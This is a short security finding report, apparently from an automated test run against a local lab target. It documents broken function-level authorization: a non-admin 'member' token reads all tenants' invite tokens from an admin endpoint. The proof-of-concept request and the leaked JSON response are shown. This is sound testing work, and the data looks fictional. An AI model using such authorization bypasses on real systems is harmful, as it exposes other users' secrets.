Security finding owasp-006-finding (full report)
Title: Broken Function-Level Authorization (BFLA)
Vulnerability class: other
Target: http://127.0.0.1:4006
Endpoint / component: GET /api/admin/invites
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: GET http://127.0.0.1:4006/api/admin/invites with header "Authorization: Bearer tok_mallory" (a member, not an admin)
  Observed side effect: BFLA CONFIRMED: member read every tenant's secret invite tokens.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Legit admin lists invites (expected):
    {"requestedBy":"admin@acme.test","role":"admin","invites":[{"id":1,"tenant":"globex","email":"cfo@globex.test","role":"admin","invite_token":"inv_3f9c-GLOBEX-ADMIN"},{"id":2,"tenant":"initech","email":"hr@initech.test","role":"manager","invite_token":"inv_7a21-INITECH-MGR"}]}
    -- Attack: member Mallory calls the same admin route:
       {"requestedBy":"mallory@acme.test","role":"member","invites":[{"id":1,"tenant":"globex","email":"cfo@globex.test","role":"admin","invite_token":"inv_3f9c-GLOBEX-ADMIN"},{"id":2,"tenant":"initech","email":"hr@initech.test","role":"manager","invite_token":"inv_7a21-INITECH-MGR"}]}
    >>> BFLA CONFIRMED: member read every tenant's secret invite tokens.
